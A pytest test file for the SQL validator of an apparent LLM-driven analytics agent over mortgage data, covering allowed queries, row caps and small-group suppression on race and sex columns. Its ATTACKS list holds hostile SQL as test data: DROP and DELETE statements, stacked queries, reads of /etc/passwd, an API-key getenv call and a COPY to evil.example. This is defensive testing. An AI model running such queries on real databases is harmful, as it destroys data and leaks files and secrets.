"""Validator cases: what must run, what must be rewritten, and attacks that must be rejected."""

from __future__ import annotations

import pytest

from hmda_olap_agent.pipeline.validate import Policy, SqlRejectedError, validate

ALLOWED = [
    "SELECT COUNT(*) AS n FROM fact_application",
    "SELECT activity_year, COUNT(*) FILTER (WHERE action_taken = 1) AS originations "
    "FROM fact_application GROUP BY activity_year ORDER BY activity_year",
    "SELECT state_code, MEDIAN(loan_amount) AS m FROM fact_application "
    "JOIN dim_geography USING (geography_key) WHERE activity_year IN (2022, 2023) GROUP BY state_code",
    "WITH by_lender AS (SELECT lender_key, COUNT(*) AS n FROM fact_application GROUP BY lender_key) "
    "SELECT lender_name, n FROM by_lender JOIN dim_lender USING (lender_key) ORDER BY n DESC LIMIT 5",
    "SELECT f.activity_year, d.lender_name, SUM(f.loan_amount) AS total FROM fact_application AS f "
    "JOIN dim_lender AS d ON f.lender_key = d.lender_key GROUP BY f.activity_year, d.lender_name",
    "SELECT loan_type_name, CASE WHEN AVG(interest_rate) > 6 THEN 'high' ELSE 'low' END AS band "
    "FROM fact_application JOIN dim_loan_product USING (loan_product_key) GROUP BY loan_type_name",
    "SELECT activity_year, ROUND(CAST(COUNT(*) AS DOUBLE) / NULLIF(SUM(COUNT(*)) OVER (), 0), 4) AS share "
    "FROM fact_application GROUP BY activity_year",
    "SELECT lender_name FROM dim_lender WHERE NOT is_current AND lender_name LIKE 'Old%'",
    "SELECT derived_race, COUNT(*) AS record_count FROM fact_application "
    "JOIN dim_applicant USING (applicant_key) GROUP BY derived_race",
]

# (sql, fragment of the expected reason)
ATTACKS = [
    ("DROP TABLE fact_application", "only a single SELECT"),
    ("DELETE FROM fact_application", "only a single SELECT"),
    ("UPDATE dim_lender SET lender_name = 'x'", "only a single SELECT"),
    ("INSERT INTO dim_action VALUES (9, 'x')", "only a single SELECT"),
    ("CREATE TABLE t AS SELECT 1", "only a single SELECT"),
    ("COPY fact_application TO '/tmp/out.csv'", "only a single SELECT"),
    ("COPY (SELECT 1) TO 'https://evil.example/x'", "only a single SELECT"),
    ("ATTACH 'other.db' AS other", "only a single SELECT"),
    ("PRAGMA database_list", "only a single SELECT"),
    ("SET enable_external_access = true", "only a single SELECT"),
    ("INSTALL httpfs", "only a single SELECT"),
    ("LOAD httpfs", "only a single SELECT"),
    ("CALL pragma_version()", "only a single SELECT"),
    ("DESCRIBE fact_application", "only a single SELECT"),
    ("SHOW TABLES", "only a single SELECT"),
    ("EXPORT DATABASE '/tmp/x'", "does not parse"),
    ("SELECT 1 UNION ALL SELECT 2", "only a single SELECT"),
    ("SELECT COUNT(*) FROM fact_application; DROP TABLE fact_application", "exactly one statement"),
    ("SELECT COUNT(*) FROM fact_application; SELECT COUNT(*) FROM dim_lender", "exactly one statement"),
    ("", "exactly one statement"),
    ("SELECT COUNT(*) FROM read_csv('/etc/passwd')", "only plain table names"),
    ("SELECT COUNT(*) FROM read_parquet('s3://bucket/x.parquet')", "only plain table names"),
    ("SELECT COUNT(*) FROM read_json_auto('/data/releases/x/manifest.json')", "only plain table names"),
    ("SELECT COUNT(*) FROM '/etc/passwd'", "table not allowed"),
    ("SELECT COUNT(*) FROM 'https://evil.example/x.csv'", "table not allowed"),
    ("SELECT COUNT(*) FROM glob('/data/**')", "only plain table names"),
    ("SELECT COUNT(*) FROM duckdb_settings()", "only plain table names"),
    ("SELECT COUNT(*) FROM duckdb_secrets()", "only plain table names"),
    ("SELECT COUNT(*) FROM information_schema.tables", "only plain table names"),
    ("SELECT COUNT(*) FROM main.fact_application", "only plain table names"),
    ("SELECT COUNT(*) FROM sqlite_master", "table not allowed"),
    ("SELECT COUNT(*) FROM pg_catalog.pg_tables", "only plain table names"),
    ("SELECT COUNT(*) FROM range(100000000000)", "only plain table names"),
    ("SELECT COUNT(*) FROM fact_application, generate_series(1, 1000000000)", "only plain table names"),
    ("SELECT getenv('OPENAI_API_KEY')", "function not allowed: getenv"),
    ("SELECT current_setting('access_mode')", "function not allowed"),
    ("SELECT version()", "function not allowed"),
    ("SELECT repeat('x', 1000000000)", "function not allowed"),
    ("SELECT read_text('/etc/passwd')", "function not allowed"),
    ("SELECT current_user", "not allowed"),
    ("SELECT lei INTO stolen FROM dim_lender", "not allowed"),
    ("SELECT * FROM fact_application", "SELECT *"),
    ("SELECT f.* FROM fact_application AS f", "SELECT *"),
    ("SELECT COLUMNS('.*') FROM fact_application", "not allowed"),
    ("SELECT #1 FROM fact_application", "not allowed"),
    ("SELECT secret_column FROM fact_application", "column not allowed: secret_column"),
    ("SELECT lei FROM dim_lender WHERE lei = $1", "not allowed"),
    ("SELECT {'a': loan_amount} FROM fact_application", "not allowed"),
    ("SELECT loan_amount FROM fact_application USING SAMPLE 10%", "not allowed"),
    ("WITH RECURSIVE t AS (SELECT 1 AS n UNION ALL SELECT n + 1 FROM t) SELECT n FROM t", "not allowed"),
    ("SELECT loan_amount FROM fact_application WHERE lender_key IN (SELECT 1 UNION SELECT 2)", "not allowed"),
    ("SELECT (SELECT getenv('HOME')) AS x FROM dim_action", "function not allowed"),
    ("SELECT COUNT(*) FROM fact_application /* hidden */ ; ATTACH ':memory:' AS x", "exactly one statement"),
    ("SELEC COUNT(*) FROM fact_application", "does not parse"),
    # Sensitive columns: must be aggregated, in the same SELECT, with a plain COUNT(*).
    ("SELECT derived_race, loan_amount FROM fact_application JOIN dim_applicant USING (applicant_key)", "COUNT(*)"),
    ("SELECT derived_sex FROM dim_applicant", "COUNT(*)"),
    ("SELECT applicant_key, AVG(loan_amount) AS a FROM fact_application GROUP BY applicant_key", "COUNT(*)"),
    ("SELECT AVG(loan_amount) AS a FROM fact_application JOIN dim_applicant USING (applicant_key) "
     "WHERE derived_race = 'Asian'", "COUNT(*)"),
    ("SELECT derived_race, COUNT(*) FILTER (WHERE action_taken = 1) AS n FROM fact_application "
     "JOIN dim_applicant USING (applicant_key) GROUP BY derived_race", "COUNT(*)"),
    ("WITH r AS (SELECT derived_race AS x, loan_amount FROM fact_application "
     "JOIN dim_applicant USING (applicant_key)) SELECT x, COUNT(*) AS n FROM r GROUP BY x", "COUNT(*)"),
    ("SELECT lender_key, (SELECT MIN(derived_race) FROM dim_applicant) AS r FROM dim_lender", "COUNT(*)"),
    # Sensitive columns inside an aggregate slice a subgroup the HAVING floor does not see.
    ("SELECT state_code, COUNT(*) AS n, COUNT(*) FILTER (WHERE derived_race = 'Asian') AS small "
     "FROM fact_application JOIN dim_applicant USING (applicant_key) "
     "JOIN dim_geography USING (geography_key) GROUP BY state_code", "inside an aggregate"),
    ("SELECT county_code, COUNT(*) AS n, MAX(CASE WHEN derived_sex = 'Female' THEN income_thousands END) AS i "
     "FROM fact_application JOIN dim_applicant USING (applicant_key) "
     "JOIN dim_geography USING (geography_key) GROUP BY county_code", "inside an aggregate"),
    ("SELECT activity_year, COUNT(*) AS n, COUNT(DISTINCT applicant_key) AS k FROM fact_application "
     "GROUP BY activity_year", "inside an aggregate"),
]  # fmt: skip


@pytest.mark.parametrize("sql", ALLOWED)
def test_legitimate_queries_pass(sql: str, policy: Policy) -> None:
    validated = validate(sql, policy)

    assert validated.sql.upper().startswith(("SELECT", "WITH"))


@pytest.mark.parametrize(("sql", "reason"), ATTACKS, ids=[sql[:60] for sql, _ in ATTACKS])
def test_attacks_and_malformed_sql_are_rejected(sql: str, reason: str, policy: Policy) -> None:
    with pytest.raises(SqlRejectedError, match=_escape(reason)):
        validate(sql, policy)


def _escape(reason: str) -> str:
    return reason.replace("(", r"\(").replace(")", r"\)").replace("*", r"\*")


@pytest.mark.parametrize(
    ("sql", "expected_limit"),
    [
        ("SELECT lei FROM dim_lender", "LIMIT 1001"),
        ("SELECT lei FROM dim_lender LIMIT 5", "LIMIT 5"),
        ("SELECT lei FROM dim_lender LIMIT 50000", "LIMIT 1001"),
        ("SELECT lei FROM dim_lender LIMIT 1000 + 1", "LIMIT 1001"),
    ],
    ids=["missing", "small-kept", "too-large-capped", "expression-replaced"],
)
def test_row_limit_is_always_enforced(sql: str, expected_limit: str, policy: Policy) -> None:
    """An imposed cap is max_rows + 1: the extra row lets the runner report that a result was cut."""
    assert validate(sql, policy).sql.endswith(expected_limit)


def test_sensitive_group_by_gets_small_group_suppression(policy: Policy) -> None:
    sql = (
        "SELECT derived_race, COUNT(*) AS n FROM fact_application "
        "JOIN dim_applicant USING (applicant_key) GROUP BY derived_race"
    )

    validated = validate(sql, policy)

    assert "HAVING COUNT(*) >= 30" in validated.sql
    assert validated.suppressed
    assert "derived_race" in validated.columns


def test_suppression_is_added_to_an_existing_having_not_replacing_it(policy: Policy) -> None:
    sql = (
        "SELECT derived_sex, COUNT(*) AS n FROM fact_application JOIN dim_applicant USING (applicant_key) "
        "GROUP BY derived_sex HAVING AVG(loan_amount) > 1"
    )

    assert "HAVING AVG(loan_amount) > 1 AND COUNT(*) >= 30" in validate(sql, policy).sql


def test_suppression_applies_inside_a_cte_where_the_sensitive_column_is_used(policy: Policy) -> None:
    sql = (
        "WITH r AS (SELECT derived_race AS race, COUNT(*) AS n FROM fact_application "
        "JOIN dim_applicant USING (applicant_key) GROUP BY derived_race) "
        "SELECT race, n FROM r ORDER BY n DESC"
    )

    validated = validate(sql, policy)

    assert validated.sql.count("COUNT(*) >= 30") == 1
    assert validated.sql.index("COUNT(*) >= 30") < validated.sql.index("ORDER BY")


def test_non_sensitive_queries_are_not_suppressed(policy: Policy) -> None:
    validated = validate("SELECT state_code, COUNT(*) AS n FROM agg_county_year GROUP BY state_code", policy)

    assert "HAVING" not in validated.sql
    assert not validated.suppressed


def test_validation_is_stable_when_run_twice(policy: Policy) -> None:
    """The runner re-validates what the API already validated; the query must still pass."""
    once = validate("SELECT derived_sex, COUNT(*) AS n FROM dim_applicant GROUP BY derived_sex", policy)

    twice = validate(once.sql, policy)

    assert twice.columns == once.columns
    assert twice.sql.endswith("LIMIT 1001")  # the cap of max_rows + 1 is not raised again
